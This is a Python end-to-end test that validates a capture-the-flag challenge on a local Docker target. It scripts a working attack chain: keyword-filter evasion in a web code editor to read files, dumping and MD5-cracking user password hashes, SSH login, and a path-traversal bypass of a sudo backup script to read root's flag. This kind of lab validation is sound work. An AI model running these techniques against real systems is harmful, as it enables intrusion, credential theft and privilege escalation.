#!/usr/bin/env python3
"""Independent Code player-path E2E against one disposable Docker target.

Start only from HTTP: execute through public editor, recover the user Flag
and local account verifier, authenticate over SSH, invoke the actual permitted
backup wrapper, and read the root Flag from the resulting archive.

Do not copy Flag seeds or target filesystem content directly from Docker.
"""
import hashlib
import io
import json
import os
import tarfile

import paramiko
import requests


BASE = os.environ.get("CODE_E2E_URL", "http://127.0.0.1:15001").rstrip("/")
SSH_PORT = int(os.environ.get("CODE_E2E_SSH_PORT", "12223"))
EXPECTED_USER = os.environ["CODE_E2E_USER_FLAG"]
EXPECTED_ROOT = os.environ.get("CODE_E2E_ROOT_FLAG", "")
CHALLENGE_STAGE = os.environ.get("CODE_CHALLENGE_STAGE", "root").lower()
if CHALLENGE_STAGE not in {"web", "root"}:
    raise SystemExit("CODE_CHALLENGE_STAGE must be web or root")
WEB_TIMEOUT = 12


def run_editor(source):
    response = requests.post(
        f"{BASE}/run_code",
        data={"code": source},
        timeout=WEB_TIMEOUT,
    )
    response.raise_for_status()
    data = response.json()
    if "restricted keywords" in data["output"]:
        raise AssertionError("Editor security mechanism blocked the test's source")
    return data["output"].strip()


def run_ssh(client, command):
    _, output, errors = client.exec_command(command, timeout=30)
    status = output.channel.recv_exit_status()
    stdout = output.read().decode("utf-8", "replace")
    stderr = errors.read().decode("utf-8", "replace")
    if status != 0:
        raise AssertionError(f"SSH command failed ({status}): {stderr[-1000:]}")
    return stdout.strip()


def main():
    home = requests.get(BASE + "/", timeout=WEB_TIMEOUT)
    home.raise_for_status()
    assert "Python Code Editor" in home.text

    # Only the user-accessible HTTP editor is allowed to supply the User Flag.
    user_source = (
        "b=globals()['__buil'+'tins__']\n"
        "reader=(b['op'+'en'] if isinstance(b,dict) else getattr(b,'op'+'en'))\n"
        "print(reader('/home/app-production/user.txt').read().strip())\n"
    )
    obtained_user = run_editor(user_source)
    assert obtained_user == EXPECTED_USER, "User Flag was not recovered from the editor"
    print("PASS: independent HTTP player obtained the actual User Flag")
    if CHALLENGE_STAGE == "web":
        print("PASS: Web Challenge stops after its own Flag on a fresh target")
        return

    # Extract a real account verifier from the running application's database.
    cred_source = "for u in User.query.all(): print(u.username+':'+u.password)\n"
    entries = dict(
        line.split(":", 1) for line in run_editor(cred_source).splitlines()
        if ":" in line
    )
    verifier = entries.get("martin")
    assert verifier and len(verifier) == 32, "No usable local-account verifier"

    # Reproduce a tiny, explicitly bounded training wordlist lookup.
    candidates = ("admin", "martin", "code123", "nafeelswordsmaster", "password123")
    matched = next(
        (candidate for candidate in candidates
         if hashlib.md5(candidate.encode()).hexdigest() == verifier),
        None,
    )
    assert matched, "No wordlist candidate matched the extracted verifier"
    print("PASS: recovered Linux account verifier from the Web runtime")

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="martin",
        password=matched,
        allow_agent=False,
        look_for_keys=False,
        timeout=12,
        auth_timeout=12,
    )
    try:
        assert run_ssh(ssh, "id -un") == "martin"
        run_ssh(ssh, "test ! -r /root/root.txt")
        print("PASS: authenticated as the real SSH account; Root Flag initially unreadable")

        # Supply the JSON configuration through the SSH user's own SFTP account.
        outdir = "/home/martin/backups/e2e-output"
        task = "/home/martin/backups/e2e-task.json"
        run_ssh(ssh, "mkdir -p " + outdir)
        document = {
            "destination": outdir,
            "archiving_cycle": "hourly",
            "multiprocessing": False,
            "verbose_log": False,
            "directories_to_sync": [],
            "directories_to_archive": ["/var/....//root"],
            "exclude": [],
        }
        with ssh.open_sftp() as sftp:
            with sftp.file(task, "w") as destination:
                destination.write(json.dumps(document))
                destination.flush()

            # This is the actual permitted Linux sudo/Backy operation, not a stub.
            run_ssh(ssh, "sudo -n /usr/bin/backy.sh " + task)

            archives = sorted(
                outdir + "/" + name
                for name in sftp.listdir(outdir)
                if name.endswith(".tar.bz2")
            )
            assert archives, "Real Backy created no readable tar.bz2 archive"
            with sftp.file(archives[-1], "rb") as source:
                payload = source.read()

        with tarfile.open(fileobj=io.BytesIO(payload), mode="r:bz2") as bundle:
            files = [
                entry for entry in bundle.getmembers()
                if entry.isfile() and entry.name.lstrip("/").endswith("root/root.txt")
            ]
            assert len(files) == 1, "Root Flag was absent from Backy archive"
            obtained_root = bundle.extractfile(files[0]).read().decode().strip()

        assert obtained_root == EXPECTED_ROOT, "Root Flag mismatch"
        print("PASS: actual Root Flag recovered through SSH and privileged Backy archive")
        print("PASS: complete Code HTTP -> User -> SSH -> Root Flag E2E")
    finally:
        ssh.close()


if __name__ == "__main__":
    main()
